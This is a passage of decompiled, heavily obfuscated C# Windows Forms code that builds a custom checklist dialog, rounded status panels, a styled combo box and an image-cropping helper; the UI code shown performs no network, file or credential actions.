					_1G.BackColor = _FM;
					num = ((int)num2 * -1026852889) ^ 0x3FD286CE;
					continue;
				case 27u:
					label3.ForeColor = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-29666282));
					num = -354036842;
					continue;
				case 6u:
					_ni.Controls.Add(label2);
					num = ((int)num2 * -57130894) ^ -826255705;
					continue;
				case 0u:
					num12 = 250;
					num = ((int)num2 * -1509883953) ^ 0xB5D65A4;
					continue;
				case 5u:
				{
					int num16;
					int num17;
					if (P_2 != null)
					{
						num16 = 23516257;
						num17 = num16;
					}
					else
					{
						num16 = 322615577;
						num17 = num16;
					}
					num = num16 ^ ((int)num2 * -905052578);
					continue;
				}
				case 35u:
					panel2.Controls.Add(panel);
					label3 = new Label();
					num = ((int)num2 * -1513973347) ^ 0x5FD2679C;
					continue;
				case 73u:
				{
					int num15;
					if (num12 < 56)
					{
						num = -252501887;
						num15 = num;
					}
					else
					{
						num = -709901742;
						num15 = num;
					}
					continue;
				}
				case 69u:
					label2.Text = P_2;
					label2.Font = font;
					label2.ForeColor = _K;
					num = ((int)num2 * -2083422054) ^ -647845944;
					continue;
				case 75u:
					value = new Label();
					num = ((int)num2 * -1129965517) ^ -120886963;
					continue;
				case 51u:
					button.DialogResult = DialogResult.OK;
					num = (int)(num2 * 240396598) ^ -229213087;
					continue;
				case 52u:
					_ni.Controls.Add(button3);
					num3 += 36;
					num = (int)(num2 * 1680904697) ^ -564209195;
					continue;
				case 20u:
					button3.Click += delegate
					{
						int num24 = 0;
						while (true)
						{
							int num25 = 1184840977;
							while (true)
							{
								uint num26;
								switch ((num26 = (uint)(num25 ^ 0x7F1F39BE)) % 5)
								{
								case 3u:
									break;
								case 2u:
								{
									int num27;
									if (num24 < _1G.Items.Count)
									{
										num25 = 1978444503;
										num27 = num25;
									}
									else
									{
										num25 = 2033444185;
										num27 = num25;
									}
									continue;
								}
								case 0u:
									_1G.SetItemChecked(num24, value: false);
									num24++;
									num25 = 594904432;
									continue;
								case 4u:
									num25 = ((int)num26 * -1715813570) ^ 0x4DCDEA12;
									continue;
								default:
									_sm(-1, CheckState.Unchecked);
									return;
								}
								break;
							}
						}
					};
					num = (int)(num2 * 34680923) ^ -589406667;
					continue;
				case 44u:
				{
					int num13;
					int num14;
					if (P_7 != null)
					{
						num13 = -1133513168;
						num14 = num13;
					}
					else
					{
						num13 = -1427785985;
						num14 = num13;
					}
					num = num13 ^ (int)(num2 * 1383071770);
					continue;
				}
				case 14u:
					label3.Text = P_7;
					label3.Font = _3E;
					num = (int)((num2 * 656523507) ^ 0x1141FE18);
					continue;
				case 28u:
					_Xh = P_4;
					_HE = P_5;
					num = ((int)num2 * -1596484075) ^ 0x11527E83;
					continue;
				case 24u:
					_ni.Font = font;
					num = (int)((num2 * 760560287) ^ 0xF7AF573);
					continue;
				case 55u:
					num = ((int)num2 * -1519509138) ^ 0x6F4B9559;
					continue;
				case 3u:
					label2.BackColor = Color.Transparent;
					label2.Location = new Point(num6, num3);
					num = ((int)num2 * -819382234) ^ 0x7BDB8024;
					continue;
				case 33u:
					panel2.Size = new Size(num10, num11);
					panel2.BackColor = ColorTranslator.FromHtml(_003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-1474008059));
					num = -1663880053;
					continue;
				case 43u:
					_1G = new CheckedListBox();
					num = -138673932;
					continue;
				case 57u:
					_ni.Controls.Add(value);
					num = ((int)num2 * -1331246089) ^ 0x7440910D;
					continue;
				case 61u:
					label.Size = new Size(num10, 30);
					_ni.Controls.Add(label);
					num3 = 52;
					num = ((int)num2 * -2053804872) ^ 0x2F6985EC;
					continue;
				case 29u:
					_1G.Location = new Point(num6, num3);
					_1G.Size = new Size(num10, num12);
					num = (int)((num2 * 830039958) ^ 0x7AB2C5C5);
					continue;
				case 1u:
					_ni.Controls.Add(panel2);
					num3 += num11 + 22;
					num = ((int)num2 * -1070637433) ^ 0xDEFE9BD;
					continue;
				case 15u:
					label2.Size = new Size(num10, height + 4);
					num = ((int)num2 * -118309942) ^ 0x598FF265;
					continue;
				case 65u:
					button = _1f(P_6, num8 - num6 - num9, num3, num9, num4, 5);
					num = ((int)num2 * -1840259573) ^ 0x70EE8FF9;
					continue;
				case 47u:
					_sm = (int num36, CheckState checkState) =>
					{
						int num24 = 0;
						long num25 = 0L;
						int num28 = default;
						bool flag = default;
						while (true)
						{
							int num26 = 1192845600;
							while (true)
							{
								uint num27;
								bool flag2;
								switch ((num27 = (uint)(num26 ^ 0x5EA7374)) % 13)
								{
								case 11u:
									break;
								default:
									return;
								case 12u:
								{
									int num34;
									int num35;
									if (num28 < _HE.Length)
									{
										num34 = -69786855;
										num35 = num34;
									}
									else
									{
										num34 = -1286705387;
										num35 = num34;
									}
									num26 = num34 ^ (int)(num27 * 1183468634);
									continue;
								}
								case 6u:
									num26 = (int)(num27 * 182784149) ^ -1159368051;
									continue;
								case 1u:
									num28 = 0;
									num26 = (int)((num27 * 1040490063) ^ 0x7227FC0C);
									continue;
								case 5u:
									if (num28 != num36)
									{
										num26 = 1934273127;
										continue;
									}
									flag2 = checkState == CheckState.Checked;
									goto IL_00fc;
								case 2u:
								{
									int num31;
									if (num28 >= _1G.Items.Count)
									{
										num26 = 1582784690;
										num31 = num26;
									}
									else
									{
										num26 = 1316265802;
										num31 = num26;
									}
									continue;
								}
								case 10u:
									num24++;
									num26 = ((int)num27 * -2078189939) ^ 0x2D4986D0;
									continue;
								case 9u:
									flag2 = _1G.GetItemChecked(num28);
									goto IL_00fc;
								case 8u:
									num25 += _HE[num28];
									num26 = ((int)num27 * -932209036) ^ 0x73C6A541;
									continue;
								case 3u:
								{
									int num32;
									int num33;
									if (flag)
									{
										num32 = 1486305155;
										num33 = num32;
									}
									else
									{
										num32 = 1474176791;
										num33 = num32;
									}
									num26 = num32 ^ ((int)num27 * -1113165561);
									continue;
								}
								case 4u:
								{
									int num29;
									int num30;
									if (_HE != null)
									{
										num29 = 1135834361;
										num30 = num29;
									}
									else
									{
										num29 = 330793328;
										num30 = num29;
									}
									num26 = num29 ^ (int)(num27 * 693746033);
									continue;
								}
								case 7u:
									num28++;
									num26 = 1852912809;
									continue;
								case 0u:
									return;
									IL_00fc:
									flag = flag2;
									num26 = 309714698;
									continue;
								}
								break;
							}
						}
					};
					num = ((int)num2 * -1974257852) ^ 0x1B5F2872;
					continue;
				case 66u:
					num7++;
					num = ((int)num2 * -190281353) ^ -1933135049;
					continue;
				default:
					_ni.Height = num3 + num4 + 26;
					try
					{
						_ni.Region = new Region(_Nd(new Rectangle(0, 0, _ni.Width, _ni.Height), 12));
					}
					catch
					{
					}
					_ni.Paint += (object obj2, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = default;
						while (true)
						{
							int num24 = -1432730875;
							while (true)
							{
								uint num25;
								switch ((num25 = (uint)(num24 ^ -597934357)) % 3)
								{
								case 2u:
									break;
								case 1u:
									goto IL_002e;
								default:
								{
									Pen pen = new Pen(_Kj, 1f);
									try
									{
										e.Graphics.DrawPath(pen, graphicsPath);
									}
									finally
									{
										if (pen != null)
										{
											while (true)
											{
												IL_0088:
												int num26 = -1909398357;
												while (true)
												{
													switch ((num25 = (uint)(num26 ^ -597934357)) % 3)
													{
													case 0u:
														break;
													default:
														goto end_IL_008d;
													case 1u:
														goto IL_00aa;
													case 2u:
														goto end_IL_008d;
													}
													goto IL_0088;
													IL_00aa:
													((IDisposable)pen).Dispose();
													num26 = (int)(num25 * 1897907899) ^ -1811657223;
													continue;
													end_IL_008d:
													break;
												}
												break;
											}
										}
									}
									graphicsPath.Dispose();
									return;
								}
								}
								break;
								IL_002e:
								graphicsPath = _Nd(new Rectangle(0, 0, _ni.Width - 1, _ni.Height - 1), 12);
								num24 = ((int)num25 * -345273218) ^ -917561175;
							}
						}
					};
					_ni.AcceptButton = button;
					while (true)
					{
						int num5 = -226251043;
						while (true)
						{
							switch ((num2 = (uint)(num5 ^ -2061143863)) % 7)
							{
							case 6u:
								break;
							case 5u:
								_ni.FormClosing += delegate
								{
									if (_ni.DialogResult != DialogResult.OK)
									{
										goto IL_0011;
									}
									goto IL_00e3;
									IL_0011:
									int num24 = 1686980774;
									goto IL_0016;
									IL_0016:
									int num26 = default;
									while (true)
									{
										uint num25;
										switch ((num25 = (uint)(num24 ^ 0x4C6F3E02)) % 9)
										{
										case 7u:
											break;
										default:
											return;
										case 0u:
											_dC.Add(num26);
											num24 = ((int)num25 * -123855182) ^ 0x78C136BF;
											continue;
										case 2u:
											goto IL_006a;
										case 5u:
											goto IL_008e;
										case 3u:
											num24 = ((int)num25 * -1991567516) ^ -713942972;
											continue;
										case 6u:
											num26++;
											num24 = 1846762516;
											continue;
										case 8u:
											return;
										case 4u:
											goto IL_00e3;
										case 1u:
											return;
										}
										break;
										IL_008e:
										int num27;
										if (_1G.GetItemChecked(num26))
										{
											num24 = 2084554334;
											num27 = num24;
										}
										else
										{
											num24 = 116277575;
											num27 = num24;
										}
										continue;
										IL_006a:
										int num28;
										if (num26 < _1G.Items.Count)
										{
											num24 = 1866709191;
											num28 = num24;
										}
										else
										{
											num24 = 926092060;
											num28 = num24;
										}
									}
									goto IL_0011;
									IL_00e3:
									_dC = new List<int>();
									num26 = 0;
									num24 = 596686646;
									goto IL_0016;
								};
								_ph = false;
								num5 = (int)(num2 * 1129721341) ^ -570356019;
								continue;
							case 4u:
								_Ok = Point.Empty;
								label.MouseDown += (object obj2, MouseEventArgs e) =>
								{
									if (e.Button == MouseButtons.Left)
									{
										while (true)
										{
											int num24 = -530349685;
											while (true)
											{
												uint num25;
												switch ((num25 = (uint)(num24 ^ -1163588046)) % 3)
												{
												case 0u:
													break;
												default:
													return;
												case 1u:
													goto IL_002f;
												case 2u:
													return;
												}
												break;
												IL_002f:
												_ph = true;
												_Ok = Control.MousePosition;
												num24 = (int)((num25 * 803211032) ^ 0x5EF530E6);
											}
										}
									}
								};
								num5 = (int)((num2 * 1432479280) ^ 0x3515AEB6);
								continue;
							case 3u:
								_ni.KeyDown += (object obj2, KeyEventArgs e) =>
								{
									if (e.KeyCode == Keys.Escape)
									{
										while (true)
										{
											int num24 = 1957866887;
											while (true)
											{
												uint num25;
												switch ((num25 = (uint)(num24 ^ 0x3CBDEDD)) % 3)
												{
												case 2u:
													break;
												default:
													return;
												case 1u:
													goto IL_002c;
												case 0u:
													return;
												}
												break;
												IL_002c:
												_ni.DialogResult = DialogResult.Cancel;
												_ni.Close();
												num24 = ((int)num25 * -2126691567) ^ -1152187581;
											}
										}
									}
								};
								num5 = ((int)num2 * -181580665) ^ -1018916333;
								continue;
							case 1u:
								_ni.CancelButton = button2;
								num5 = ((int)num2 * -1932902661) ^ 0x3E45C4C2;
								continue;
							case 2u:
								_dC = null;
								num5 = ((int)num2 * -40283300) ^ 0x1C0DBEF2;
								continue;
							default:
								label.MouseMove += delegate
								{
									if (_ph)
									{
										while (true)
										{
											int num24 = 981043399;
											while (true)
											{
												uint num25;
												switch ((num25 = (uint)(num24 ^ 0x4F77E9F6)) % 3)
												{
												case 0u:
													break;
												default:
													return;
												case 1u:
													goto IL_002d;
												case 2u:
													return;
												}
												break;
												IL_002d:
												Point mousePosition = Control.MousePosition;
												_ni.Left += mousePosition.X - _Ok.X;
												_ni.Top += mousePosition.Y - _Ok.Y;
												_Ok = mousePosition;
												num24 = (int)((num25 * 603103627) ^ 0x3C3F143A);
											}
										}
									}
								};
								label.MouseUp += delegate
								{
									_ph = false;
								};
								_ni.ShowDialog(P_0);
								return _dC;
							}
							break;
						}
					}
				}
				break;
			}
		}
	}

	public static Panel _eG(out Label P_0)
	{
		Panel _6g = default;
		Label label = default;
		while (true)
		{
			int num = 1427547221;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ 0x2E8732F8)) % 9)
				{
				case 6u:
					break;
				case 3u:
					_6g = new Panel();
					_6g.Size = new Size(120, 26);
					num = (int)((num2 * 1537286115) ^ 0x2AC00280);
					continue;
				case 2u:
					label = new Label();
					label.AutoSize = false;
					num = ((int)num2 * -373419079) ^ 0x2870DDD3;
					continue;
				case 1u:
					label.TextAlign = ContentAlignment.MiddleLeft;
					label.BackColor = Color.Transparent;
					label.ForeColor = _7d;
					label.Font = _ab;
					num = (int)(num2 * 1760227750) ^ -668426136;
					continue;
				case 0u:
					label.Location = new Point(22, 0);
					num = (int)((num2 * 38615949) ^ 0x25CC432A);
					continue;
				case 7u:
					_6g.Paint += (object obj, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _6g.Width - 1, _6g.Height - 1), 13);
						Pen pen = new Pen(_Kj, 1f);
						try
						{
							e.Graphics.DrawPath(pen, graphicsPath);
						}
						finally
						{
							if (pen != null)
							{
								while (true)
								{
									IL_0057:
									int num3 = -315475918;
									while (true)
									{
										uint num4;
										switch ((num4 = (uint)(num3 ^ -824812133)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_005c;
										case 2u:
											goto IL_007a;
										case 1u:
											goto end_IL_005c;
										}
										goto IL_0057;
										IL_007a:
										((IDisposable)pen).Dispose();
										num3 = (int)((num4 * 427799797) ^ 0x26689EAE);
										continue;
										end_IL_005c:
										break;
									}
									break;
								}
							}
						}
						graphicsPath.Dispose();
						if (_6g.Tag is bool)
						{
							goto IL_00a9;
						}
						int num5 = 0;
						goto IL_00e3;
						IL_00e3:
						bool flag = (byte)num5 != 0;
						int num6 = -713915561;
						goto IL_00ae;
						IL_00d0:
						num5 = (((bool)_6g.Tag) ? 1 : 0);
						goto IL_00e3;
						IL_00a9:
						num6 = -1269423266;
						goto IL_00ae;
						IL_00ae:
						while (true)
						{
							Color di;
							SolidBrush solidBrush;
							uint num4;
							switch ((num4 = (uint)(num6 ^ -824812133)) % 4)
							{
							case 3u:
								break;
							case 1u:
								goto IL_00d0;
							case 0u:
								if (!flag)
								{
									num6 = ((int)num4 * -1340676802) ^ 0x6CAC77E5;
									continue;
								}
								di = _Di;
								goto IL_010a;
							default:
								{
									di = _4H;
									goto IL_010a;
								}
								IL_010a:
								solidBrush = new SolidBrush(di);
								try
								{
									e.Graphics.FillEllipse(solidBrush, 11, _6g.Height / 2 - 3, 6, 6);
									return;
								}
								finally
								{
									if (solidBrush != null)
									{
										while (true)
										{
											IL_0134:
											int num7 = -1289681537;
											while (true)
											{
												switch ((num4 = (uint)(num7 ^ -824812133)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_0139;
												case 1u:
													goto IL_0157;
												case 2u:
													goto end_IL_0139;
												}
												goto IL_0134;
												IL_0157:
												((IDisposable)solidBrush).Dispose();
												num7 = ((int)num4 * -1428917751) ^ 0x6BFBA0F7;
												continue;
												end_IL_0139:
												break;
											}
											break;
										}
									}
								}
							}
							break;
						}
						goto IL_00a9;
					};
					num = (int)((num2 * 428625708) ^ 0x477C2993);
					continue;
				case 5u:
					label.Size = new Size(96, 26);
					_6g.Controls.Add(label);
					P_0 = label;
					num = (int)(num2 * 1214162393) ^ -994959746;
					continue;
				case 4u:
					_6g.BackColor = _Rd;
					_6g.Region = new Region(_Nd(new Rectangle(0, 0, 120, 26), 13));
					num = ((int)num2 * -2133329866) ^ -160311870;
					continue;
				default:
					return _6g;
				}
				break;
			}
		}
	}

	public static void _zJ(Panel P_0, Label P_1, string P_2, bool P_3)
	{
		if (P_0 == null)
		{
			goto IL_0006;
		}
		goto IL_00a6;
		IL_0006:
		int num = 39081208;
		goto IL_000b;
		IL_000b:
		int num3 = default;
		Size size = default;
		while (true)
		{
			int num6;
			uint num2;
			switch ((num2 = (uint)(num ^ 0x33F71BF9)) % 7)
			{
			case 2u:
				break;
			case 1u:
				num3 = 96;
				num = (int)((num2 * 504134077) ^ 0x193FED11);
				continue;
			case 5u:
				P_0.Width = num3;
				P_0.Tag = P_3;
				num = 1683735116;
				continue;
			case 4u:
			{
				num3 = size.Width + 40;
				int num4;
				int num5;
				if (num3 < 96)
				{
					num4 = -546186125;
					num5 = num4;
				}
				else
				{
					num4 = -1891103261;
					num5 = num4;
				}
				num = num4 ^ ((int)num2 * -1881285156);
				continue;
			}
			case 6u:
				return;
			case 0u:
				goto IL_00a6;
			default:
				{
					P_0.BackColor = (P_3 ? _Rd : _4E);
					try
					{
						P_0.Region = new Region(_Nd(new Rectangle(0, 0, P_0.Width, P_0.Height), 13));
					}
					catch
					{
					}
					if (P_1 != null)
					{
						goto IL_00fe;
					}
					goto IL_0144;
				}
				IL_00fe:
				num6 = 1011482472;
				goto IL_0103;
				IL_0144:
				P_0.Invalidate();
				num6 = 1991859818;
				goto IL_0103;
				IL_0103:
				while (true)
				{
					switch ((num2 = (uint)(num6 ^ 0x33F71BF9)) % 4)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						P_1.Text = P_2;
						P_1.Width = num3 - 26;
						num6 = ((int)num2 * -213861474) ^ -1433375459;
						continue;
					case 2u:
						goto IL_0144;
					case 3u:
						return;
					}
					break;
				}
				goto IL_00fe;
			}
			break;
		}
		goto IL_0006;
		IL_00a6:
		size = TextRenderer.MeasureText(P_2, _ab);
		num = 1322638706;
		goto IL_000b;
	}

	public static Panel _pj(out Label P_0)
	{
		Panel _jc = new Panel();
		_jc.Height = 26;
		Label label = default;
		while (true)
		{
			int num = -1175118141;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -364149961)) % 7)
				{
				case 0u:
					break;
				case 3u:
					_jc.Controls.Add(label);
					num = ((int)num2 * -2046980343) ^ -1464482840;
					continue;
				case 2u:
					label.AutoSize = false;
					label.TextAlign = ContentAlignment.MiddleLeft;
					num = ((int)num2 * -521015595) ^ 0x77495F9E;
					continue;
				case 4u:
					label.BackColor = Color.Transparent;
					label.ForeColor = _gg;
					label.Font = _ab;
					num = (int)(num2 * 1015742868) ^ -2028241846;
					continue;
				case 6u:
					P_0 = label;
					num = (int)(num2 * 2010223245) ^ -507744394;
					continue;
				case 5u:
					_jc.BackColor = _QC;
					_jc.Paint += (object obj, PaintEventArgs e) =>
					{
						e.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
						GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _jc.Width - 1, _jc.Height - 1), 13);
						try
						{
							Pen pen = new Pen(_Ej, 1f);
							try
							{
								e.Graphics.DrawPath(pen, graphicsPath);
							}
							finally
							{
								if (pen != null)
								{
									while (true)
									{
										IL_0057:
										int num3 = 138753646;
										while (true)
										{
											uint num4;
											switch ((num4 = (uint)(num3 ^ 0x72DA4963)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_005c;
											case 1u:
												goto IL_007a;
											case 2u:
												goto end_IL_005c;
											}
											goto IL_0057;
											IL_007a:
											((IDisposable)pen).Dispose();
											num3 = ((int)num4 * -1507634581) ^ 0x49D38480;
											continue;
											end_IL_005c:
											break;
										}
										break;
									}
								}
							}
						}
						finally
						{
							if (graphicsPath != null)
							{
								while (true)
								{
									IL_0096:
									int num5 = 815668386;
									while (true)
									{
										uint num4;
										switch ((num4 = (uint)(num5 ^ 0x72DA4963)) % 3)
										{
										case 0u:
											break;
										default:
											goto end_IL_009b;
										case 1u:
											goto IL_00b9;
										case 2u:
											goto end_IL_009b;
										}
										goto IL_0096;
										IL_00b9:
										((IDisposable)graphicsPath).Dispose();
										num5 = ((int)num4 * -1700470945) ^ 0x104A0445;
										continue;
										end_IL_009b:
										break;
									}
									break;
								}
							}
						}
						int num6 = _jc.Height / 2;
						SolidBrush solidBrush = new SolidBrush(_tF);
						try
						{
							e.Graphics.FillEllipse(solidBrush, 11, num6 - 3, 6, 6);
						}
						finally
						{
							if (solidBrush != null)
							{
								while (true)
								{
									IL_0101:
									int num7 = 1754832762;
									while (true)
									{
										uint num4;
										switch ((num4 = (uint)(num7 ^ 0x72DA4963)) % 3)
										{
										case 2u:
											break;
										default:
											goto end_IL_0106;
										case 1u:
											goto IL_0124;
										case 0u:
											goto end_IL_0106;
										}
										goto IL_0101;
										IL_0124:
										((IDisposable)solidBrush).Dispose();
										num7 = (int)(num4 * 1797614362) ^ -591865219;
										continue;
										end_IL_0106:
										break;
									}
									break;
								}
							}
						}
					};
					label = new Label();
					num = ((int)num2 * -1639916034) ^ 0x68A7575C;
					continue;
				default:
					return _jc;
				}
				break;
			}
		}
	}

	public static void _dd(Panel P_0, Label P_1, string P_2)
	{
		if (P_0 == null)
		{
			goto IL_0003;
		}
		goto IL_0051;
		IL_0003:
		int num = -1007533765;
		goto IL_0008;
		IL_0008:
		int num3 = default;
		Size size = default;
		while (true)
		{
			uint num2;
			switch ((num2 = (uint)(num ^ -932656422)) % 8)
			{
			case 4u:
				break;
			case 7u:
				if (P_1 != null)
				{
					num = ((int)num2 * -2095531482) ^ -1573084022;
					continue;
				}
				goto IL_00e6;
			case 0u:
				goto IL_0051;
			case 5u:
				P_0.Width = num3;
				num = (int)((num2 * 1835299639) ^ 0x4E856BEE);
				continue;
			case 1u:
				return;
			case 2u:
				P_1.Location = new Point(23, 0);
				num = ((int)num2 * -1671718275) ^ -726303906;
				continue;
			case 3u:
				num3 = size.Width + 34;
				num = (int)(num2 * 151954984) ^ -445084097;
				continue;
			default:
				{
					P_1.Size = new Size(num3 - 30, P_0.Height);
					P_1.Text = P_2;
					goto IL_00e6;
				}
				IL_00e6:
				try
				{
					P_0.Region = new Region(_Nd(new Rectangle(0, 0, P_0.Width, P_0.Height), 13));
				}
				catch
				{
				}
				P_0.Invalidate();
				return;
			}
			break;
		}
		goto IL_0003;
		IL_0051:
		size = TextRenderer.MeasureText(P_2, _ab);
		num = -967803119;
		goto IL_0008;
	}

	public static ComboBox _VK(int P_0, int P_1, int P_2, int P_3)
	{
		ComboBox _hL = new _MI();
		while (true)
		{
			int num = -596925931;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -483626771)) % 9)
				{
				case 7u:
					break;
				case 2u:
					_hL.BackColor = _FM;
					num = (int)((num2 * 373626901) ^ 0x561967A8);
					continue;
				case 8u:
					_hL.ForeColor = _7d;
					_hL.Font = _Wj;
					_hL.DrawMode = DrawMode.OwnerDrawFixed;
					num = ((int)num2 * -922658064) ^ 0x1430C1F2;
					continue;
				case 4u:
					_hL.Size = new Size(P_2, P_3);
					num = ((int)num2 * -1490416377) ^ 0xDEDF1E;
					continue;
				case 5u:
					_hL.FlatStyle = FlatStyle.Flat;
					num = (int)((num2 * 607233165) ^ 0x32EDE7E1);
					continue;
				case 1u:
					_hL.Location = new Point(P_0, P_1);
					num = (int)((num2 * 1560389724) ^ 0xFFB49A0);
					continue;
				case 0u:
					_hL.ItemHeight = 22;
					num = ((int)num2 * -2029237554) ^ 0x749149B6;
					continue;
				case 3u:
					_hL.DropDownStyle = ComboBoxStyle.DropDownList;
					num = ((int)num2 * -1702697896) ^ -1662847810;
					continue;
				default:
					_hL.DrawItem += (object obj, DrawItemEventArgs e) =>
					{
						if (e.Index < 0)
						{
							goto IL_000c;
						}
						goto IL_00f8;
						IL_000c:
						int num3 = 875270350;
						goto IL_0011;
						IL_0011:
						SolidBrush solidBrush = default;
						SolidBrush solidBrush2 = default;
						bool flag = default;
						while (true)
						{
							uint num4;
							Color qL;
							switch ((num4 = (uint)(num3 ^ 0x32A05562)) % 8)
							{
							case 3u:
								break;
							case 6u:
								e.Graphics.DrawString(_hL.Items[e.Index].ToString(), _hL.Font, solidBrush, e.Bounds.X + 8, e.Bounds.Y + 4);
								num3 = (int)((num4 * 879923204) ^ 0xF010F78);
								continue;
							case 0u:
								goto IL_00ae;
							case 1u:
								solidBrush2.Dispose();
								if (!flag)
								{
									num3 = (int)(num4 * 1489733642) ^ -1247626033;
									continue;
								}
								qL = _qL;
								goto IL_011d;
							case 5u:
								goto IL_00f8;
							case 7u:
								qL = _7d;
								goto IL_011d;
							case 4u:
								return;
							default:
								{
									solidBrush.Dispose();
									return;
								}
								IL_011d:
								solidBrush = new SolidBrush(qL);
								num3 = 371997020;
								continue;
							}
							break;
						}
						goto IL_000c;
						IL_00ae:
						Color color = _FM;
						goto IL_00ba;
						IL_00ba:
						solidBrush2 = new SolidBrush(color);
						e.Graphics.FillRectangle(solidBrush2, e.Bounds);
						num3 = 1534337139;
						goto IL_0011;
						IL_00f8:
						flag = (e.State & DrawItemState.Selected) == DrawItemState.Selected;
						if (!flag)
						{
							num3 = 1003478890;
							goto IL_0011;
						}
						color = _oi;
						goto IL_00ba;
					};
					return _hL;
				}
				break;
			}
		}
	}

	[CompilerGenerated]
	private static void _9I(object P_0, ThreadExceptionEventArgs P_1)
	{
		_5i(P_1.Exception);
	}

	[CompilerGenerated]
	private static void _df(object P_0, UnhandledExceptionEventArgs P_1)
	{
		_5i(P_1.ExceptionObject as Exception);
	}

	[MethodImpl(MethodImplOptions.NoInlining)]
	[CompilerGenerated]
	private static Panel _rk(Control P_0, int P_1, int P_2, string P_3)
	{
		Panel panel = new Panel();
		GraphicsPath graphicsPath = default;
		Label label = default;
		while (true)
		{
			int num = -603218497;
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -535706035)) % 10)
				{
				case 9u:
					break;
				case 0u:
					panel.BackColor = _oi;
					graphicsPath = new GraphicsPath();
					graphicsPath.AddEllipse(0, 0, 18, 18);
					num = ((int)num2 * -216675881) ^ 0x13C3BDEA;
					continue;
				case 7u:
					panel.Region = new Region(graphicsPath);
					graphicsPath.Dispose();
					num = (int)(num2 * 1953675483) ^ -2094483541;
					continue;
				case 3u:
					label = _RK(P_3, 0, -1, 18, 18, _qL, ContentAlignment.MiddleCenter);
					num = ((int)num2 * -1200883184) ^ -874959997;
					continue;
				case 5u:
					panel.Size = new Size(18, 18);
					num = ((int)num2 * -268409844) ^ 0x6FFFB8E1;
					continue;
				case 1u:
					panel.Controls.Add(label);
					num = (int)(num2 * 237940258) ^ -240452969;
					continue;
				case 2u:
					P_0.Controls.Add(panel);
					num = ((int)num2 * -1323286947) ^ -800008135;
					continue;
				case 4u:
					panel.Location = new Point(P_1, P_2);
					num = ((int)num2 * -868697082) ^ 0x703B71F6;
					continue;
				case 6u:
					label.Font = new Font(_003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-808905496), 9f, FontStyle.Bold);
					num = -1643427588;
					continue;
				default:
					return panel;
				}
				break;
			}
		}
	}

	[CompilerGenerated]
	private static Image _ed(byte[] P_0)
	{
		if (P_0 == null)
		{
			return null;
		}
		Image result = default;
		try
		{
			MemoryStream memoryStream = new MemoryStream(P_0);
			try
			{
				Image image = Image.FromStream(memoryStream);
				try
				{
					int num = Math.Min(image.Width, image.Height);
					Bitmap bitmap = new Bitmap(num, num);
					Graphics graphics = Graphics.FromImage(bitmap);
					try
					{
						graphics.DrawImage(image, new Rectangle(0, 0, num, num), new Rectangle((image.Width - num) / 2, (image.Height - num) / 2, num, num), GraphicsUnit.Pixel);
					}
					finally
					{
						if (graphics != null)
						{
							while (true)
							{
								IL_0068:
								int num2 = 1087515535;
								while (true)
								{
									uint num3;
									switch ((num3 = (uint)(num2 ^ 0x3B09E566)) % 3)
									{
									case 0u:
										break;
									default:
										goto end_IL_006d;
									case 1u:
										goto IL_008b;
									case 2u:
										goto end_IL_006d;
									}
									goto IL_0068;
									IL_008b:
									((IDisposable)graphics).Dispose();
									num2 = ((int)num3 * -1510311708) ^ -142915200;
									continue;
									end_IL_006d:
									break;
								}
								break;
							}
						}
					}
					result = bitmap;
				}
				finally
				{
					if (image != null)
					{
						while (true)
						{
							IL_00ae:
							int num4 = 1422964771;
							while (true)
							{
								uint num3;
								switch ((num3 = (uint)(num4 ^ 0x3B09E566)) % 3)
								{
								case 2u:
									break;
								default:
									goto end_IL_00b3;
								case 1u:
									goto IL_00d1;
								case 0u:
									goto end_IL_00b3;
								}
								goto IL_00ae;
								IL_00d1:
								((IDisposable)image).Dispose();
								num4 = ((int)num3 * -1065066151) ^ 0x77533EE1;
								continue;
								end_IL_00b3:
								break;
							}
							break;
						}
					}
				}
			}
			finally
			{
				if (memoryStream != null)
				{
					while (true)
					{
						IL_00eb:
						int num5 = 83450999;
						while (true)
						{
							uint num3;
							switch ((num3 = (uint)(num5 ^ 0x3B09E566)) % 3)
							{
							case 0u:
								break;
							default:
								goto end_IL_00f0;
							case 1u:
								goto IL_010e;
							case 2u:
								goto end_IL_00f0;
							}
							goto IL_00eb;
							IL_010e:
							((IDisposable)memoryStream).Dispose();
							num5 = (int)((num3 * 590976351) ^ 0x3DEFA074);
							continue;
							end_IL_00f0:
							break;
						}
						break;
					}
				}
			}
		}
		catch
		{
			while (true)
			{
				IL_0126:
				int num6 = 456255576;
				while (true)
				{
					uint num3;
					switch ((num3 = (uint)(num6 ^ 0x3B09E566)) % 3)
					{
					case 2u:
						break;
					default:
						goto end_IL_012b;
					case 1u:
						goto IL_0149;
					case 0u:
						goto end_IL_012b;
					}
					goto IL_0126;
					IL_0149:
					result = null;
					num6 = (int)(num3 * 209229587) ^ -283147511;
					continue;
					end_IL_012b:
					break;
				}
				break;
			}
		}
		return result;
	}

